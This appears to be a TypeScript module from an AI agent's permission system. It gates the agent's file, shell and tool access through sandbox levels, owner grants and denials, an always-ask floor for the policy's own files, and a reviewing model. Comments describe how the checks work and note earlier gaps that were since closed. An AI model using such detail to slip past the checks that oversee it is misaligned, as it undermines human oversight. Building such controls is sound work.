  tags: Map<string, boolean>;
}

export interface PermissionsInit {
  agentDir: string;
  chatId?: string;
  cwd: string;
  levelEnv?: string;
  home?: string;
  /** Tests skip the Landstrip probe. */
  landstrip?: LandstripStatus;
  /** Scratch space that counts as workspace; the temp directories by default (tests keep their fixtures out). */
  scratch?: readonly string[];
  /** The owner's own words, as the engine passed them (`CYPHER_OWNER_WORDS`); undefined when it passed none. */
  ownerWords?: OwnerWords;
  /**
   * The task this chat belongs to (round 6, W3): a workspace's id for it and its threads, a plan's for its
   * sessions (`CYPHER_TASK_ID`). Chats of one task are never each other's "other task".
   */
  taskId?: string;
  /** The chat's live level file (level.ts); by default the one the engine writes for `chatId`. */
  levelFile?: string;
  /** The workspace bot id (`CYPHER_BOT_ID`), when this run belongs to one. */
  botId?: string;
  /** The workspace's display name (`CYPHER_BOT_NAME`), when this run belongs to one. */
  botName?: string;
  /** A read-only subagent's access (config.ts `ACCESS_CAPS`); by default `CYPHER_SUBAGENT_ACCESS`, as the engine passes it. */
  access?: AccessName;
  /** Serialized seed grants (`CYPHER_PERMISSION_SEED`) for a new topic; undefined falls back to session env. */
  permissionSeed?: string;
  /**
   * How ripgrep is fetched when neither the agent dir nor PATH has one (discover.ts `ripgrepFor`): the hosts
   * pass Pi's own (`piRipgrepFetch`), started at once and waited for before the first index. Tests pass none.
   */
  fetchRipgrep?: RipgrepFetch;
  /** Tests running over fixed fixture repositories may share immutable git probe results across instances. */
  gitCache?: GitProbeCache;
}

/** How long the sensitive-file discovery waits for a ripgrep fetch before it walks without one. */
const RIPGREP_FETCH_WAIT_MS = 20_000;

/**
 * Every way a request can be allowed (round 6, W1). Each goes through `Permissions.gate` before it allows:
 * the owner's denials (denials.ts) and the floor's `before` rows (floor.ts) are consulted on all of them.
 * A request with no matching denial and no floor row passes as before: no prompt, no judge call.
 */
export const ENTRY_POINTS = {
  "file:policy": "a file tool's access the policy allows by default (a read in the project, a write in the workspace)",
  "file:grant": "a file tool's access an earlier approval covers",
  "file:rule": "a file tool's access a saved rule covers",
  "request_permission": "paths asked for ahead that are already allowed",
  "tool:setting": "an MCP or extension tool whose setting is allow",
  "tool:approval": "an MCP or extension tool an earlier approval or rule covers",
  "bash:outside": "a command a saved rule allows outside the sandbox, or one that only inspects",
  "bash:sandbox": "a command that runs in the sandbox",
  "bash:escalate": "a command run outside the sandbox on review",
} as const;
export type EntryPoint = keyof typeof ENTRY_POINTS;

/** The file tools (the extension's own, and apply_patch) and the access each asks for. */
export const FILE_TOOL_ACCESS: Readonly<Record<string, Capability>> = { read: "read", ls: "read", grep: "read", find: "read", write: "write", edit: "write", apply_patch: "write" };

// The shell reader's `git rev-parse --show-toplevel` (iteration 3).
setGitTop((dir) => gitRoots(dir).top);

function gitRoots(cwd: string): { top?: string; gitDirs: string[]; gitDir?: string; common?: string } {
  try {
    const out = execFileSync("git", ["rev-parse", "--show-toplevel", "--absolute-git-dir", "--git-common-dir"], {
      cwd,
      encoding: "utf8",
      stdio: ["ignore", "pipe", "ignore"],
      timeout: 5000,
    })
      .trim()
      .split("\n");
    const [top, gitDir, common] = out;
    const resolveDir = (dir: string | undefined) => {
      if (!dir) return undefined;
      try {
        return realpathSync.native(dir.startsWith("/") ? dir : join(cwd, dir));
      } catch {
        return undefined;
      }
    };
    let own = resolveDir(gitDir);
    let shared = resolveDir(common);
    const root = resolveDir(top);
    // A linked worktree's git directory points back at it (`gitdir`): a
    // `.git` file that names another repository's directory without that
    // back-pointer is not this checkout's, and earns none of its trust.
    if (own && root && own !== join(root, ".git")) {
      const resolved = (path: string | undefined) => {
        try {
          return path ? realpathSync.native(resolvePath(own!, path)) : undefined;
        } catch {
          return undefined;
        }
      };
      let back: string | undefined;
      try {
        back = resolved(dirname(readFileSync(join(own, "gitdir"), "utf8").trim()));
      } catch {
        // A submodule's git directory names its checkout in core.worktree instead.
        try {
          back = resolved(/^\s*worktree\s*=\s*(.+)$/m.exec(readFileSync(join(own, "config"), "utf8"))?.[1]?.trim());
        } catch {
          back = undefined;
        }
      }
      if (back !== root) {
        own = undefined;
        shared = undefined;
      }
    }
    if (!own) return { gitDirs: [] };
    return {
      top: root,
      gitDir: own,
      common: shared,
      gitDirs: [...new Set([own, shared].filter((dir): dir is string => dir !== undefined))],
    };
  } catch {
    return { gitDirs: [] };
  }
}

export class Permissions {
  readonly agentDir: string;
  readonly chatId: string | undefined;
  readonly home: string;
  readonly audit: AuditLog;
  readonly grants: GrantStore;
  /** What this task made (created.ts): the facts a danger over its own leavings rests on. */
  readonly created: CreatedStore;
  /** The owner's Deny clicks in this chat, by action class (denials.ts). */
  readonly denials: Denials;
  /** The task this chat belongs to (`PermissionsInit.taskId`). */
  readonly taskId: string | undefined;
  /** Each `gate` call's entry point, for tests (round 6, W1): undefined unless a test sets it to a list. */
  gated: { entry: EntryPoint; held?: string }[] | undefined;
  readonly status: LandstripStatus;
  config!: PermissionsConfig;
  level!: LevelName;
  paths!: PathContext;
  warnings: string[] = [];
  /** A command prefix from the settings runs before every command (it may export variables). */
  shellPrefix = false;
  private readonly levelEnv: string | undefined;
  /** The workspace bot id (`CYPHER_BOT_ID`), when set by the engine. */
  private readonly botId: string | undefined;
  /** Sanitized workspace display name (`CYPHER_BOT_NAME`), when set by the engine. */
  private readonly botName: string | undefined;
  /** A read-only subagent's access: every level tightened, the level capped (config.ts `ACCESS_CAPS`). */
  readonly access: AccessName | undefined;
  /**
   * The owner's own words (explicit.ts): what a person typed in this chat,
   * and the instruction a plan carries out. The only text a danger may run
   * on without a dialog. Undefined when the engine passed none.
   */
  ownerWords: OwnerWords | undefined;
  /**
   * Set by the extension: the owner's words as the engine knows them now.
   * A Pi process outlives the turn it was started for, so what it started
   * with lacks every message the owner sent since. Undefined result: none
   * newer could be had, and the words at hand stand.
   */
  ownerWordsNow?: () => Promise<OwnerWords | undefined>;
  /**
   * Set by the extension: the level the engine holds this run to now (its `PermissionLevel` call), as a
   * sandbox wire name. Undefined result: the engine couldn't be asked, and no higher level is taken.
   */
  levelNow?: () => Promise<string | undefined>;
  /** The chat's live level file (level.ts), and its stamp when last read. */
  readonly levelPath: string | undefined;
  private levelSeen = "";
  /** The level the run was moved to since it started; undefined while it is at the one it started with. */
  private liveLevel: LevelName | undefined;
  /** Explicit seed grants passed at construction (`PermissionsInit.permissionSeed`). */
  private readonly permissionSeed: string | undefined;
  private readonly hasPermissionSeed: boolean;
  private cwd: string;
  private extraRoots: string[] = [];
  private baseRoots: string[] = [];
  private gitDirs: string[] = [];
  /** A linked worktree's own git directory and the repository's, when they differ (`compile` lets git write them). */
  private worktreeGit: { gitDir: string; common: string } | undefined;
  /**
   * The project rules apply in: the repository (its shared git directory's
   * parent, so every worktree of a repository shares its rules), else the
   * working directory.
   */
  project = "";
  private scratchDirs: readonly string[];
  /** The user's file as last read, to notice another process's edits. */
  private configStamp = "";
  private readonly homeIndex: HomeIndexCache;
  private readonly fetchRipgrep: RipgrepFetch | undefined;
  private readonly gitCache: GitProbeCache | undefined;
  private approvalQueue: Promise<unknown> = Promise.resolve();
  /** Approvals of in-flight calls the Runtime patch hooks consult (apply_patch). */
  readonly inflight = new Map<string, Approved>();
  private sensitiveCache: { at: number; key: string; paths: ConcretePaths } | undefined;
  private proxy: Promise<FilterProxy | undefined> | undefined;
  private readonly proxyToken = randomBytes(18).toString("base64url");
  /** Running bash calls, for the filter proxy's domain questions (latest last). */
  private readonly commands = new Map<string, { command: string; ctx: RequestContext; domains: Set<string> }>();

  constructor(init: PermissionsInit) {
    const env = hostEnv();
    this.scratchDirs = init.scratch ?? tempDirs();
    this.agentDir = init.agentDir;
    this.chatId = init.chatId;
    this.home = init.home ?? homedir();
    this.levelEnv = init.levelEnv;
    this.botId = ("botId" in init ? init.botId : env.CYPHER_BOT_ID) || undefined;
    this.botName = sanitizeWorkspaceName("botName" in init ? init.botName : env.CYPHER_BOT_NAME);
    this.access = init.access ?? accessName(env[ACCESS_ENV]);
    this.hasPermissionSeed = "permissionSeed" in init;
    this.permissionSeed = init.permissionSeed;
    this.levelPath = init.levelFile ?? levelFile(init.agentDir, init.chatId);
    this.ownerWords = init.ownerWords;
    this.cwd = init.cwd;
    this.audit = new AuditLog(init.agentDir, init.chatId);
    this.grants = new GrantStore(init.chatId);
    this.created = new CreatedStore(init.chatId, ledgerFile(init.agentDir, init.chatId));
    this.taskId = ("taskId" in init ? init.taskId : env.CYPHER_TASK_ID) || undefined;
    this.created.ledger.task = this.taskId;
    this.taint = new Ledger(init.agentDir ? taintFile(init.agentDir, init.chatId) : undefined, init.chatId);
    this.denials = new Denials(denialsFile(init.agentDir, init.chatId), init.chatId);
    this.status = init.landstrip ?? landstripStatus();
    this.homeIndex = new HomeIndexCache(join(init.agentDir, "cypher-permissions", "home-index.json"), this.home);
    this.fetchRipgrep = init.fetchRipgrep;
    this.gitCache = init.gitCache;
    this.repositories = init.gitCache?.repositories ?? new Map();
    this.gitFacts = init.gitCache?.facts ?? new Map();
    // Started now, so it is usually there by the first sandboxed command (`concretePaths` waits for it).
    if (this.fetchRipgrep && this.status.available) void ripgrepFor(this.agentDir, this.fetchRipgrep, 0);
    this.reload(init.cwd, []);
  }

  private gitRootsOf(dir: string): { top?: string; gitDirs: string[]; gitDir?: string; common?: string } {
    if (!this.gitCache) return gitRoots(dir);
    let cached = this.gitCache.roots.get(dir);
    if (!cached) {
      cached = gitRoots(dir);
      this.gitCache.roots.set(dir, cached);
    }
    return cached;
  }

  /** Whether the extension enforces anything on this host and level. */
  get enforcing(): boolean {
    return this.status.available && this.level !== "full-access";
  }

  /**
   * Full access on a host that can sandbox: nothing is sandboxed, checked or reviewed, but the floor
   * (floor.ts) still asks the owner (`fullAccessCommand`, `fullAccessFiles`, `fullAccessTool`).
   */
  get floorOnly(): boolean {
    return this.status.available && this.level === "full-access";
  }

  /**
   * Take the level the owner set since the run started (level.ts), before a decision: a stat when the
   * chat's level file is unchanged. A stricter level is taken from the file; a higher one only as the
   * engine confirms it (`levelNow`), whatever the file says. Returns the level when it changed.
   */
  async syncLevel(): Promise<LevelName | undefined> {
    if (!this.levelPath) return undefined;
    const stamp = levelStamp(this.levelPath);
    if (stamp === this.levelSeen) return undefined;
    this.levelSeen = stamp;
    const written = readLevelFile(this.levelPath);
    if (written === undefined || written === this.level) return undefined;
    let next = above(written, this.level) ? this.level : written;
    let confirmed: LevelName | undefined;
    if (this.levelNow) {
      try {
        confirmed = levelName(await this.levelNow());
      } catch {
        // The engine couldn't be asked: only a stricter level is taken.
      }
    }
    if (confirmed) next = confirmed;
    next = capLevel(next, this.access);
    // The engine says otherwise than the file (forged, or written a moment before the engine held the run to
    // it): asked again at the next decision, not taken from the file.
    if (confirmed !== written) this.levelSeen = "";
    if (next === this.level) return undefined;
    const from = this.level;
    this.liveLevel = next;
    this.level = next;
    this.sensitiveCache = undefined;
    this.audit.write({ tool: "level", decision: "allow", decidedBy: "user", reason: `the permission level changed from ${from} to ${next}` });
    return next;
  }

  /** Apply a live level pushed directly from the trusted engine/harness control channel. */
  applyLiveLevel(wireLevel: string): LevelName | undefined {
    const parsed = levelName(wireLevel);
    if (!parsed) return undefined;
    const next = capLevel(parsed, this.access);
    if (this.levelPath) this.levelSeen = levelStamp(this.levelPath);
    if (next === this.level) return undefined;
    const from = this.level;
    this.liveLevel = next;
    this.level = next;
    this.sensitiveCache = undefined;
    this.audit.write({ tool: "level", decision: "allow", decidedBy: "user", reason: `the permission level changed from ${from} to ${next}` });
    return next;
  }

  /** This session's working directory (never `process.cwd()` in a shared worker). */
  get currentCwd(): string {
    return this.cwd;
  }

  get roots(): readonly string[] {
    return this.paths.roots;
  }

  /**
   * More scratch space (writable like the workspace, `PermissionsInit.scratch`) learned after the
   * start: a runtime's own working folder it names later, e.g. an Antigravity conversation's
   * artifact folder (agy-driver/driver.ts `artifactDir`). Canonical where it exists (or its parent).
   */
  addScratch(dir: string): void {
    let canonical = resolvePath(dir);
    try {
      canonical = realpathSync.native(canonical);
    } catch {
      try {
        canonical = join(realpathSync.native(dirname(canonical)), basename(canonical));
      } catch {
        // Neither exists yet: kept as given (a later realpath that differs falls to the owner).
      }
    }
    if (this.scratchDirs.includes(canonical)) return;
    this.scratchDirs = [...this.scratchDirs, canonical];
    if (this.paths) this.loadConfigFor([...this.paths.roots]);
  }

  /** Re-read the configuration and the session's grants and roots. */
  reload(cwd: string, entries: readonly Entry[]): void {
    this.cwd = cwd;
    let canonicalCwd = cwd;
    try {
      canonicalCwd = realpathSync.native(cwd);
    } catch {
      // A missing cwd stays as given.
    }
    const git = this.gitRootsOf(canonicalCwd);
    this.gitDirs = git.gitDirs;
    this.worktreeGit = git.gitDir && git.common && git.gitDir !== git.common ? { gitDir: git.gitDir, common: git.common } : undefined;
    this.project = git.common ? (basename(git.common) === ".git" ? dirname(git.common) : git.common) : canonicalCwd;
    if (!this.gitCache) this.gitFacts.clear();
    this.baseRoots = [...new Set([canonicalCwd, ...(git.top ? [git.top] : [])])];
    this.extraRoots = this.rootsFromEntries(entries);
    const roots = [...new Set([...this.baseRoots, ...this.extraRoots])];
    this.loadConfigFor(roots);
    this.created.restore(entries);
    this.grants.restore(entries);
    // A workspace chat's new topic keeps the grants the topic before it had,
    // imported once (the entries then carry them).
    const seed = this.hasPermissionSeed ? this.permissionSeed : hostEnv()[SEED_ENV];
    for (const grant of seedGrants(entries, seed, this.chatId)) {
      this.grants.add(grant);
      this.appendEntry?.(GRANT_ENTRY, grant);
    }
    this.grants.turn = userTurns(entries);
  }

  private loadConfigFor(roots: string[]): void {
    this.configStamp = this.readStamp();
    const loaded = loadConfig(this.agentDir, roots);
    this.config = capAccess(loaded.config, this.access);
    this.warnings = loaded.warnings;
    this.level = capLevel(this.liveLevel ?? resolveLevel(this.levelEnv, this.config), this.access);
    this.paths = new PathContext({
      roots,
      sensitive: this.config.sensitive,
      protectedPatterns: this.config.protected,
      self: this.config.self,
      writableSupport: this.config.writableSupport,
      permissionSystem: this.config.permissionSystem,
      scratch: this.scratchDirs,
      // A workspace bot's folder lies in Cypher's data: for its own chats it is the project.
      ownFolders: ownFolders(roots, this.agentDir),
      home: this.home,
    });
    this.sensitiveCache = undefined;
  }

  private readStamp(): string {
    try {
      const stat = statSync(join(this.agentDir, CONFIG_FILE), { bigint: true });
      return `${stat.mtimeNs}:${stat.ctimeNs}:${stat.ino}:${stat.size}`;
    } catch {
      return "";
    }
  }

  /** Re-read the user's file when another process changed it (a rule saved in another chat). */
  refresh(): void {
    if (this.readStamp() !== this.configStamp) this.loadConfigFor([...this.paths.roots]);
  }

  /** The user messages on the branch: a task grant lasts until the next one. */
  setTurn(entries: readonly Entry[]): void {
    this.grants.turn = userTurns(entries);
  }

  private rootsFromEntries(entries: readonly Entry[]): string[] {
    const roots: string[] = [];
    for (const entry of entries) {
      if (entry.type !== "custom" || entry.customType !== ROOT_ENTRY) continue;
      const data = entry.data as { path?: string; action?: string; chatId?: string } | undefined;
      if (!data || typeof data.path !== "string") continue;
      if (this.chatId && data.chatId !== this.chatId) continue;
      const index = roots.indexOf(data.path);
      if (data.action === "remove") {
        if (index >= 0) roots.splice(index, 1);
      } else if (index < 0) roots.push(data.path);
    }
    return roots;
  }

  get extraWorkspaceRoots(): readonly string[] {
    return this.extraRoots;
  }

  classify(path: string, cwd = this.cwd): Classification {
    return this.paths.classify(this.paths.canonical(path, cwd));
  }

  verdict(capability: Capability, classification: Classification): Verdict {
    return decide(this.config, this.level, classification, capability);
  }

  private ruleCovers(capability: Capability, path: string): boolean {
    // No rule lets the permission system's own files be written (the always-ask floor).
    if (this.systemWrite(capability, path)) return false;
    return this.config.rules.some((rule) => (capability === "read" || rule.capability === "write") && isUnder(path, rule.path) && this.ruleApplies(rule));
  }

  /** A write to one of the permission system's own files (config.ts): only the user approves one, file by file. */
  private systemWrite(capability: Capability, path: string): boolean {
    return capability === "write" && this.paths.isPermissionSystem(path) !== undefined;
  }

  /**
   * A grant that lets a file tool touch this path. One of the permission
   * system's own files is covered only by a grant the user gave for that
   * very file: approving a folder never hands over the policy inside it.
   */
  private fileGrant(capability: Capability, path: string): Grant | undefined {
    if (!this.systemWrite(capability, path)) return this.grants.findForFile(capability, path);
    return this.ownerSystemGrant(path);
  }

  /** The owner's own grant for writing exactly this file of the permission system (request_permission's card). */
  private ownerSystemGrant(path: string): Grant | undefined {
    return this.grants.all().find((grant) => grant.pattern === undefined && grant.capability === "write" && grant.approvedBy === "user" && grant.paths.includes(path));
  }

  /**
   * The permission-system file this write would hold on the floor: none when the owner themself just
   * granted writing exactly that file (fixes 2026-12, item 1: the floor asks the owner, and the owner
   * already answered; a folder, a rule or the reviewing model never stands in for that answer).
   */
  private systemFloorPath(capability: Capability, path: string): string | undefined {
    if (!this.systemWrite(capability, path)) return undefined;
    return this.ownerSystemGrant(path) ? undefined : path;
  }

  /**
   * The synchronous check every filesystem operation runs: may this call touch
   * this canonical path? Throws PermissionDenied otherwise.
   */
  assert(capability: Capability, path: string, approved: Approved | undefined): string {
    const canonical = this.paths.canonical(path, this.cwd);
    if (!this.enforcing) return canonical;
    const classification = this.paths.classify(canonical);
    const verdict = this.verdict(capability, classification);
    if (verdict.kind === "allow") return canonical;
    if (approved?.covers(capability, canonical)) return canonical;
    for (const flight of this.inflight.values()) if (flight.covers(capability, canonical)) return canonical;
    const grant = this.fileGrant(capability, canonical);
    if (grant) return canonical;
    if (this.ruleCovers(capability, canonical) && classification.zone !== "sensitive") return canonical;
    const reason = verdict.kind === "deny" ? verdict.reason : `${describe(classification)} needs approval to ${capability}`;
    throw new PermissionDenied(`Permission denied: ${reason}. ${ELEVATE_HINT}`);
  }

  /** `mkdir -p` towards an approved write. */
  assertMkdir(path: string, approved: Approved | undefined): string {
    const canonical = this.paths.canonical(path, this.cwd);
    if (approved?.coversParentOf(canonical)) return canonical;
    return this.assert("write", path, approved);
  }

  /** Serialize dialogs so parallel tool calls never stack approvals on the user. */
  private serialized<T>(task: () => Promise<T>): Promise<T> {
    const next = this.approvalQueue.then(task, task);
    this.approvalQueue = next.catch(() => undefined);
    return next;
  }

  /**
   * What "Always in …" names: the project's folder, "this chat" when the project is a quick chat's
   * scratch folder (`…/cypher-scratch/<chat id>`, scratch.ts) or a memory-pass folder, or the
   * workspace's display name (`CYPHER_BOT_NAME`, falling back to "this workspace") when the project
   * is a workspace bot's internal folder (`…/bots/<bot id>`). The rule it keeps is unchanged either
   * way: scope `project`, keyed by the canonical folder path.
   */
  get projectName(): string {
    if (this.projectIsChat) return THIS_CHAT;
    if (this.projectIsWorkspace) return this.botName ?? THIS_WORKSPACE;
    if (isMemoryPassFolder(this.project)) return THIS_CHAT;
    return basename(this.project) || this.project;
  }

  /** Whether the project is a quick chat's scratch folder (scratch.ts): the card names it "this chat". */
  get projectIsChat(): boolean {
    return isScratchFolder(this.project);
  }

  /**
   * Whether the project is a workspace bot's internal folder: detected via `ownFolders` under the
   * running instance's data root, with fallbacks when `agentDir` is absent/custom (`CYPHER_BOT_ID`
   * matching `…/bots/<id>`, or the general store bot-folder shape in scratch.ts).
   */
  get projectIsWorkspace(): boolean {
    if (this.projectIsChat) return false;
    if (this.agentDir && ownFolders([this.project], this.agentDir).length > 0) return true;
    if (this.botId && basename(this.project) === this.botId && basename(dirname(this.project)) === "bots") return true;
    return isWorkspaceBotFolder(this.project);
  }

  /**
   * Authorize one tool call's accesses before it runs, asking when needed.
   * The returned approvals cover exactly the canonical paths requested.
   */
  async authorize(requests: readonly AccessRequest[], call: CallInfo, ctx: RequestContext): Promise<AuthResult> {
    const approved = new Approved();
    if (!this.enforcing) return { ok: true, approved };
    this.refresh();
    // The widest approval this call used, for its row in Cypher.
    const order = ["rule", "once", "chat", "always"] as const;
    let scope: PermissionRecord["scope"];
    const used = (next: NonNullable<PermissionRecord["scope"]>) => {
      if (!scope || order.indexOf(next) > order.indexOf(scope)) scope = next;
    };
    for (const request of requests) {
      const classification = this.classify(request.path, ctx.cwd);
      const canonical = classification.path;
      const verdict = this.verdict(request.capability, classification);
      // Every allow below consults the owner's denials and the floor first (round 6, W1, `gate`): held, it is reviewed.
      const held = verdict.kind === "deny" ? undefined : await this.gate(verdict.kind === "allow" ? "file:policy" : this.fileGrant(request.capability, canonical) ? "file:grant" : "file:rule", this.fileClass(call.tool, request.capability, [canonical], request.op), { permissionSystemPath: this.systemFloorPath(request.capability, canonical) });
      if (verdict.kind === "allow" && !held) continue;
      if (verdict.kind === "deny") {
        this.audit.write({ tool: call.tool, capability: request.capability, zone: classification.zone, guard: classification.guard, paths: [canonical], decision: "deny", decidedBy: "policy", reason: verdict.reason });
        return { ok: false, reason: `Permission denied: ${verdict.reason}.` };
      }
      const grant = held ? undefined : this.fileGrant(request.capability, canonical);
      if (grant) {
        this.audit.write({ tool: call.tool, capability: request.capability, zone: classification.zone, guard: classification.guard, paths: [canonical], decision: "allow", decidedBy: "grant", grantId: grant.id, scope: grant.scope });
        this.grants.used(grant);
        approved.add(request.capability, canonical);
        used("rule");
        continue;
      }
      if (!held && classification.zone !== "sensitive" && this.ruleCovers(request.capability, canonical)) {
        this.audit.write({ tool: call.tool, capability: request.capability, zone: classification.zone, guard: classification.guard, paths: [canonical], decision: "allow", decidedBy: "rule" });
        approved.add(request.capability, canonical);
        used("rule");
        continue;
      }
      const outcome = await this.serialized(async () => {
        // An earlier dialog in the queue may have allowed it meanwhile.
        if (!held && (this.fileGrant(request.capability, canonical) || (classification.zone !== "sensitive" && this.ruleCovers(request.capability, canonical)))) {
          return { allowed: true as const, scope: "rule" as const, by: "rule" as const };
        }
        return this.elevate(
          {
            capability: request.capability,
            classifications: [classification],
            key: verdict.kind === "elevate" ? verdict.key : "held",
            mode: verdict.kind === "elevate" && verdict.mode === "assisted" ? "assisted" : "ask",
            held,
            tool: call.tool,
            justification: call.justification,
            diff: request.diff,
          },
          ctx,
        );
      });
      if (!outcome.allowed) return { ok: false, reason: outcome.reason, abort: outcome.abort };
      approved.add(request.capability, canonical);
      used(recordScope(outcome.scope));
      if (outcome.scope !== "once" && outcome.scope !== "rule") this.persistGrant(request.capability, [classification], outcome.scope, outcome.by);
    }
    // What this chat's file tools write is this task's (round 5): code it runs later is read (`taskWrote`).
    if (call.tool === "write" || call.tool === "edit") for (const request of requests) if (request.capability === "write") this.noteWritten(this.classify(request.path, ctx.cwd).path);
    return { ok: true, approved, ...(scope ? { record: { outcome: "allowed", scope } } : {}) };
  }

  /**
   * `request_permission`: ask ahead for paths the file tools will touch.
   * Commands never get extra paths: one that needs them runs outside the
   * sandbox instead (`requestEscalation`). Returns text for the agent.
   */
  async requestPermission(
    input: { capability: Capability; paths?: string[]; reason?: string },
    ctx: RequestContext,
  ): Promise<{ ok: boolean; text: string; abort?: boolean; record?: PermissionRecord }> {
    if (!this.enforcing) return { ok: true, text: "Permission control is not active here; nothing to request." };
    this.refresh();
    const requested = input.paths ?? [];
    if (requested.length === 0) return { ok: false, text: "Name the paths the file tools need." };
    const classifications = requested.map((path) => this.classify(path, ctx.cwd));
    const verdicts = classifications.map((item) => this.verdict(input.capability, item));
    const denied = verdicts.find((verdict) => verdict.kind === "deny");
    if (denied && denied.kind === "deny") {
      this.audit.write({ tool: "request_permission", capability: input.capability, paths: classifications.map((item) => item.path), decision: "deny", decidedBy: "policy", reason: denied.reason });
      return { ok: false, text: `Denied: ${denied.reason}.` };
    }
    const elevations = verdicts.filter((verdict): verdict is Extract<Verdict, { kind: "elevate" }> => verdict.kind === "elevate");
    // Every request consults the owner's denials and the floor (round 6, W1), whether its paths need an elevation or not
    // (iteration 3: one that elevated went straight to the judge, past another task's working tree).
    const held = await this.gate("request_permission", this.fileClass("request_permission", input.capability, classifications.map((item) => item.path)));
    if (held) {
      const outcome = await this.serialized(() => this.elevate({ capability: input.capability, classifications, key: "held", mode: "ask", tool: "request_permission", justification: input.reason, held }, ctx));
      if (!outcome.allowed) return { ok: false, text: outcome.reason, abort: outcome.abort };
      return { ok: true, text: `Allowed once: ${classifications.map((item) => item.path).join(", ")}.` };
    }
    if (elevations.length === 0) {
      return { ok: true, text: `Already allowed: ${classifications.map((item) => item.path).join(", ")}. Run the tool again; if it still fails, the cause is not a permission.` };
    }
    // The strictest elevation decides the mode.
    const order = ["sensitive.read", "sensitive.write", "self.write", "protected.write"];
    const key = elevations.map((verdict) => verdict.key).sort((a, b) => (order.indexOf(a) + 1 || 99) - (order.indexOf(b) + 1 || 99))[0];
    const mode = elevations.some((verdict) => verdict.mode === "ask") ? "ask" : elevations[0].mode;
    const outcome = await this.serialized(() =>
      this.elevate(
        { capability: input.capability, classifications, key, mode: mode === "assisted" ? "assisted" : "ask", tool: "request_permission", justification: input.reason },
        ctx,
      ),
    );
    if (!outcome.allowed) return { ok: false, text: outcome.reason, abort: outcome.abort };
    const scope = outcome.scope === "rule" ? "once" : outcome.scope;
    if (scope === "once") {
      const sensitive = classifications.some((item) => item.zone === "sensitive");
      this.grants.add(newGrant({ capability: input.capability, paths: classifications.map((item) => item.path), sensitive: sensitive || undefined, scope, approvedBy: outcome.by, chatId: this.chatId }));
    } else {
      this.persistGrant(input.capability, classifications, scope, outcome.by);
    }
    return {
      ok: true,
      record: { outcome: "allowed", scope: recordScope(scope) },
      text: `Approved (${describeScope(scope, this.projectName)}) for the file tools (read, write, edit, ls, grep, find): ${classifications.map((item) => item.path).join(", ")}. Run the file tool now. Commands never get this: a command that needs it (ssh, git, a CLI reading credentials) runs again with \`escalate\`.`,
    };
  }

  /** Set by the host (`useHost`): persist a custom session entry. */
  appendEntry?: (type: string, data: unknown) => void;

  /**
   * Take the chat's host (host.ts `ChatHost`): its session entries, its
   * transcript, and the engine's current owner words and level. Call once,
   * before the first decision.
   */
  useHost(host: ChatHost): void {
    this.appendEntry = (type, data) => host.appendEntry(type, data);
    this.transcript = () => host.transcript();
    if (host.ownerWordsNow) this.ownerWordsNow = () => host.ownerWordsNow!();
    if (host.levelNow) this.levelNow = () => host.levelNow!();
  }

  private persistGrant(capability: Capability, classifications: Classification[], scope: Exclude<Scope, "once" | "rule">, by: Grant["approvedBy"]): void {
    const sensitive = classifications.some((item) => item.zone === "sensitive");
    const paths = classifications.map((item) => item.path);
    if (scope === "always" || scope === "project") {
      if (sensitive) return;
      const project = scope === "project" ? this.project : undefined;
      for (const path of paths) {
        const rule = { capability, path, createdAt: new Date().toISOString(), ...(project ? { project } : {}) };
        appendRule(this.agentDir, rule);
        this.config.rules.push(rule);
      }
      this.configStamp = this.readStamp();
      return;
    }
    const grant = newGrant({ capability, paths, sensitive: sensitive || undefined, scope, approvedBy: by, chatId: this.chatId, ...(scope === "task" ? { turn: this.grants.turn } : {}) });
    this.grants.add(grant);
    if (scope === "chat") this.appendEntry?.(GRANT_ENTRY, grant);
  }

  revoke(id: string): Grant | undefined {
    const match = this.grants.all().find((grant) => grant.id === id || grant.id.startsWith(id));
    const grant = match ? this.grants.remove(match.id) : undefined;
    if (grant?.scope === "chat") this.appendEntry?.(REVOKE_ENTRY, { id: grant.id, chatId: this.chatId });
    return grant;
  }

  addRoot(path: string): void {
    this.appendEntry?.(ROOT_ENTRY, { path, action: "add", chatId: this.chatId });
  }

  removeRoot(path: string): void {
    this.appendEntry?.(ROOT_ENTRY, { path, action: "remove", chatId: this.chatId });
  }

  // --- The reviewing model -----------------------------------------------------

  private get healthPath(): string {
    return join(this.agentDir, "cypher-permissions", "judge-health.json");
  }

  /** Whether review is paused after failures, and why (shared by every Pi process: one runs per turn). */
  judgePaused(now = Date.now()): string | undefined {
    const health = this.readHealth();
    if (!health.pausedUntil || health.pausedUntil <= now) return undefined;
    const until = new Date(health.pausedUntil).toTimeString().slice(0, 5);
    return `Automatic review is paused until ${until}: ${health.reason ?? "the reviewing model kept failing"}.`;
  }

  private readHealth(): ReviewHealth {
    try {
      return JSON.parse(readFileSync(this.healthPath, "utf8"));
    } catch {
      return {};
    }
  }

  private writeHealth(health: ReviewHealth): void {
    try {
      mkdirSync(dirname(this.healthPath), { recursive: true });
      writeFileSync(this.healthPath, JSON.stringify(health), { mode: 0o600 });
    } catch {
      // Health is a convenience; review still fails safe without it.
    }
  }

  /**
   * Note how a review went. A sign-in failure pauses review for 30 minutes;
   * two timeouts in a row for 10. Paused, requests skip the wait and go
   * straight to the user, with one line saying why.
   */
  private noteReview(result: "ok" | "timeout" | "auth" | "error", why?: string): void {
    if (result === "ok") {
      const health = this.readHealth();
      if (health.timeouts || health.pausedUntil || health.lastFailure) this.writeHealth({});
      return;
    }
    if (result === "auth") {
      this.writeHealth({ pausedUntil: Date.now() + 30 * 60_000, reason: `the reviewing model could not sign in${why ? ` (${why})` : ""}; sign in again` });
      return;
    }
    if (result === "timeout") {
      const timeouts = (this.readHealth().timeouts ?? 0) + 1;
      this.writeHealth(timeouts >= 2 ? { pausedUntil: Date.now() + 10 * 60_000, reason: "the reviewing model timed out twice in a row", timeouts: 0 } : { timeouts });
    }
  }

  /**
   * Ask the reviewing model about one request. Its verdict decides: an
   * approval runs the call, and an ask stands only with a concern from the
   * closed list (judge.ts `CONCERN_TABLE`); an ask without one runs once.
   * A model that cannot decide (none here, paused, an error, a timeout or
   * an unreadable answer after the retry) is the floor's `no-judge` row:
   * the owner is asked, with the reason.
   */
  private async review(
    request: Omit<JudgeRequest, "level" | "workspaceRoots" | "userMessages" | "recentToolCalls">,
    ctx: RequestContext,
  ): Promise<Review> {
    const review = await this.reviewOnce(request, ctx);
    // No reviewing model decided: kept with the health file for Settings → Permissions (fixes 2026-12, item 3).
    if (review.state === "unavailable" && review.cause && !ctx.signal?.aborted) {
      const health = this.readHealth();
